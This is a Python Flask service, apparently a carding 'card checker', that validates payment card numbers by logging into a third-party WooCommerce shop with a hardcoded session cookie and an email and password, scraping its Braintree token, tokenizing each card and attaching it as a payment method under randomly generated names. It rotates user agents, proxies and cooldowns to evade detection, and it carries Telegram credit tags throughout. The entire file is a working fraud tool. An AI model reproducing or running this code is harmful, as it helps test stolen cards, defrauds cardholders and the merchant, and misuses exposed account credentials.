import base64, json, random, re, string, threading, time, uuid
from flask import Flask, jsonify, request
import requests
requests.packages.urllib3.disable_warnings()

app = Flask(__name__)

SITE_DOMAIN = "https://jobstars.com"
PORT = 7011
CREDIT = "https://t.me/nylpn"

COOKIE_NAME = "wordpress_logged_in_408ba0d7accf4ad10ee474c6bcd894d5"
COOKIE_VAL = ("cornelius.mike%7C1795853212%7CGOLciDlSYCirMTQ50LqpVW3fu4U7WUisf3bnZdsom8Q"
              "%7C91f489bfadabd1e44296a28779f327b8a9a19c21edc9bcca652caff0826a0aa9")
FALLBACK_EMAILS = [("nairobiangoon1@gmail.com", "sIFUNATED")]

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36",
]

COOLDOWN_SEC = 22
_cooldown_until = {}
_rot_lock = threading.RLock()

#─────t.me/npnbit4─────
def pick_ua():
    return random.choice(UA_POOL)

#─────t.me/npnbit4─────
def gen_name():
    firsts = ["John","James","Robert","Michael","William","David","Richard","Joseph"]
    lasts  = ["Smith","Johnson","Williams","Brown","Jones","Garcia","Miller","Davis"]
    return random.choice(firsts), random.choice(lasts)


def gen_email():
    return f"user{''.join(random.choices(string.digits, k=6))}@gmail.com"


def is_logged_in(html):
    return ("woocommerce-MyAccount-navigation" in html
            or "woocommerce-MyAccount-content" in html
            or "/my-account/customer-logout" in html)


def mark_cooldown(key):
    with _rot_lock:
        _cooldown_until[key] = time.monotonic() + COOLDOWN_SEC


def cooled_down(key):
    return time.monotonic() < _cooldown_until.get(key, 0.0)


def next_auth_mode():
    with _rot_lock:
        if not cooled_down("cookie"):
            return "cookie"
        for email, _ in FALLBACK_EMAILS:
            k = f"email:{email.split('@')[0]}"
            if not cooled_down(k):
                return k
        return "cookie"


def parse_proxy(p):
    if not p:
        return None
    p = p.strip()
    if "://" in p:
        return p
    parts = p.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

#─────t.me/npnbit4─────
def login_with_email(session, email, password):
    try:
        r = session.get(f"{SITE_DOMAIN}/my-account/", timeout=(8, 20))
    except Exception as e:
        return False, f"GET: {type(e).__name__}"
    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"
    if is_logged_in(r.text):
        return True, None
    m = re.search(r'name="woocommerce-login-nonce" value="([^"]+)"', r.text)
    if not m:
        return False, "no login nonce"
    try:
        r2 = session.post(f"{SITE_DOMAIN}/my-account/", data={
            "username": email, "password": password,
            "woocommerce-login-nonce": m.group(1),
            "_wp_http_referer": "/my-account/",
            "login": "Log in",
        }, timeout=(8, 25), allow_redirects=True)
    except Exception as e:
        return False, f"POST: {type(e).__name__}"
    if is_logged_in(r2.text) or "customer-logout" in r2.text:
        return True, None
    return False, "login failed"


def acquire_session(mode, proxy):
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": pick_ua()})
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    if mode == "cookie":
        try:
            s.cookies.set(COOKIE_NAME, COOKIE_VAL, domain="jobstars.com", path="/")
        except Exception:
            pass
        try:
            r = s.get(f"{SITE_DOMAIN}/my-account/", timeout=(8, 20))
            if r.status_code == 200 and is_logged_in(r.text):
                return s, "cookie", None
        except Exception:
            pass
        return s, "cookie", "cookie not logged in"
    if mode.startswith("email:"):
        for email, pw in FALLBACK_EMAILS:
            if f"email:{email.split('@')[0]}" == mode:
                ok, err = login_with_email(s, email, pw)
                return (s, mode, None) if ok else (s, mode, err)
        return s, mode, "email not found"
    return s, mode, "unknown mode"

#─────t.me/npnbit4─────
def tokenize_card(session, cc, mm, yy, cvv, bt_token, proxy):
    gql = {
        "clientSdkMetadata": {"source": "client", "integration": "custom",
                              "sessionId": str(uuid.uuid4())},
        "query": ("mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) "
                  "{ tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }"),
        "variables": {"input": {
            "creditCard": {"number": cc, "expirationMonth": mm.zfill(2),
                           "expirationYear": f"20{yy[-2:]}", "cvv": cvv},
            "options": {"validate": False}}},
        "operationName": "TokenizeCreditCard",
    }
    try:
        r = requests.post("https://payments.braintree-api.com/graphql", json=gql,
                          headers={
                              "Authorization": f"Bearer {bt_token}",
                              "Braintree-Version": "2018-05-10",
                              "Content-Type": "application/json",
                              "User-Agent": session.headers.get("User-Agent", pick_ua()),
                          },
                          proxies=({"http": proxy, "https": proxy} if proxy else None),
                          timeout=(8, 20), verify=False)
    except Exception as e:
        return None, f"tokenize net: {type(e).__name__}"
    try:
        j = r.json()
    except ValueError:
        return None, f"tokenize non-json {r.status_code}"
    if j.get("errors"):
        return None, j["errors"][0].get("message", "tokenize error")
    tok = (j.get("data") or {}).get("tokenizeCreditCard", {}).get("token")
    if not tok:
        return None, "no card token"
    return tok, None


def parse_card(raw):
    parts = [x for x in re.split(r"[|/: ]+", raw.strip()) if x]
    if len(parts) < 4:
        raise ValueError("format: cc|mm|yy|cvv")
    cc, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    if not (cc.isdigit() and 13 <= len(cc) <= 19):
        raise ValueError("invalid card number")
    if not (mm.isdigit() and 1 <= int(mm) <= 12):
        raise ValueError("invalid month")
    if len(yy) == 4:
        yy = yy[2:]
    if not yy.isdigit():
        raise ValueError("invalid year")
    if not (cvv.isdigit() and 3 <= len(cvv) <= 4):
        raise ValueError("invalid cvv")
    return cc, mm, yy, cvv


def html_to_text(html):
    if not html:
        return ""
    txt = re.sub(r'<script[^>]*>.*?</script>', ' ', html, flags=re.DOTALL | re.IGNORECASE)
    txt = re.sub(r'<style[^>]*>.*?</style>', ' ', txt, flags=re.DOTALL | re.IGNORECASE)
    txt = re.sub(r'<[^>]+>', ' ', txt)
    txt = (txt.replace('&nbsp;', ' ').replace('&amp;', '&')
              .replace('&lt;', '<').replace('&gt;', '>')
              .replace('&quot;', '"').replace('&#39;', "'"))
    return re.sub(r'\s+', ' ', txt).strip()


def check_card(card_tuple, proxy):
    t0 = time.time()
    cc, mm, yy, cvv = card_tuple
    mode = next_auth_mode()
    session, mode_used, auth_err = acquire_session(mode, proxy)

    base = {
        "card": f"{cc}|{mm}|{yy}|{cvv}",
        "gateway": "Braintree",
        "credit": CREDIT,
        "proxy": proxy or "none",
        "time": 0.0,
    }

    def err(stage, msg):
        base.update({"stage": stage, "error": msg, "response": "",
                     "time": round(time.time()-t0, 2)})
        return base

    if auth_err:
        return err("auth", auth_err)

    try:
        session.get(f"{SITE_DOMAIN}/", timeout=(8, 12))
        time.sleep(random.uniform(0.3, 0.7))
        session.get(f"{SITE_DOMAIN}/my-account/payment-methods/", timeout=(8, 12))
        time.sleep(random.uniform(0.2, 0.5))
    except Exception:
        pass
#─────t.me/npnbit4─────
    try:
        r = session.get(f"{SITE_DOMAIN}/my-account/add-payment-method/", timeout=(8, 20))
    except Exception as e:
        return err("payment_get", f"{type(e).__name__}")
    if r.status_code != 200:
        return err("payment_get", f"HTTP {r.status_code}")
    html = r.text

    enc = re.search(r'eyJ2ZXJzaW9uIjoy[^"\']+', html)
    if not enc:
        return err("bt_token", "no bt token")

    bt_token = None
    try:
        b64 = enc.group(0).replace('\\u0026', '&').replace('\\/', '/')
        b64 = re.sub(r'[^a-zA-Z0-9+/=_-].*$', '', b64)
        pad = 4 - (len(b64) % 4)
        if pad != 4:
            b64 += '=' * pad
        j = json.loads(base64.b64decode(b64).decode("utf-8"))

        def find_bt(o):
            if isinstance(o, dict):
                if "authorizationFingerprint" in o:
                    return o["authorizationFingerprint"]
                for v in o.values():
                    x = find_bt(v)
                    if x:
                        return x
            elif isinstance(o, list):
                for it in o:
                    x = find_bt(it)
                    if x:
                        return x
            return None
        bt_token = find_bt(j)
    except Exception as e:
        return err("bt_decode", f"{type(e).__name__}: {str(e)[:100]}")
    if not bt_token:
        return err("bt_token", "no authorizationFingerprint")

    pm_nonce_m = re.search(r'name="woocommerce-add-payment-method-nonce" value="([^"]+)"', html)
    if not pm_nonce_m:
        return err("payment_nonce", "no woocommerce-add-payment-method-nonce")
    pm_nonce = pm_nonce_m.group(1)

    card_token, tok_err = tokenize_card(session, cc, mm, yy, cvv, bt_token, proxy)
    if tok_err:
        return err("tokenize", tok_err)

    first, last = gen_name()
    email = gen_email()
    try:
        r2 = session.post(f"{SITE_DOMAIN}/my-account/add-payment-method/",
                          data={
                              "payment_method": "braintree_cc",
                              "braintree_cc_nonce_key": card_token,
                              "braintree_cc_device_data": json.dumps({"correlation_id": str(uuid.uuid4())}),
                              "braintree_cc_3ds_nonce_key": "",
                              "woocommerce-add-payment-method-nonce": pm_nonce,
                              "_wp_http_referer": "/my-account/add-payment-method/",
                              "woocommerce_add_payment_method": "1",
                              "billing_first_name": first,
                              "billing_last_name": last,
                              "billing_email": email,
                          },
                          headers={"Content-Type": "application/x-www-form-urlencoded"},
                          timeout=(8, 25), allow_redirects=True)
    except Exception as e:
        return err("attach_post", f"{type(e).__name__}: {str(e)[:100]}")

    body = r2.text
    site_msg = ""
    for m in re.finditer(
        r'<(?:ul|div)[^>]*class="[^"]*woocommerce-(?:error|message|info)[^"]*"[^>]*>(.*?)</(?:ul|div)>',
        body, re.DOTALL | re.IGNORECASE):
        t = html_to_text(m.group(1))
        if t:
            site_msg = t
            break
    if not site_msg:
        m_err = re.search(r'There was an error saving your payment method[^<]*', body, re.IGNORECASE)
        if m_err:
            site_msg = m_err.group(0)

    base.update({
        "stage": "attach",
        "http_status": r2.status_code,
        "response": site_msg,
        "time": round(time.time()-t0, 2),
    })
    return base

#─────t.me/npnbit4─────
@app.route("/BraintreeAuth", methods=["GET"])
def braintree_auth():
    lista = (request.args.get("lista") or "").strip()
    proxy = parse_proxy(request.args.get("proxy") or "")
    if not lista:
        return jsonify({"error": "missing ?lista=cc|mm|yy|cvv", "credit": CREDIT}), 400
    try:
        card = parse_card(lista)
    except ValueError as e:
        return jsonify({"error": str(e), "card": lista, "credit": CREDIT}), 400
    try:
        result = check_card(card, proxy)
    except Exception as e:
        result = {
            "stage": "uncaught",
            "error": f"{type(e).__name__}: {str(e)[:200]}",
            "response": "",
            "card": f"{card[0]}|{card[1]}|{card[2]}|{card[3]}",
            "gateway": "Braintree",
            "credit": CREDIT,
            "proxy": proxy or "none",
            "time": 0.0,
        }
    return jsonify(result)

#─────t.me/npnbit4─────
@app.route("/health", methods=["GET"])
def health():
    return jsonify({"ok": True, "credit": CREDIT})

#─────t.me/npnbit4─────
if __name__ == "__main__":
    print(f"[+] BraintreeAuth API on 0.0.0.0:{PORT}  (credit: {CREDIT})", flush=True)
    app.run(host="0.0.0.0", port=PORT, debug=False, threaded=True)
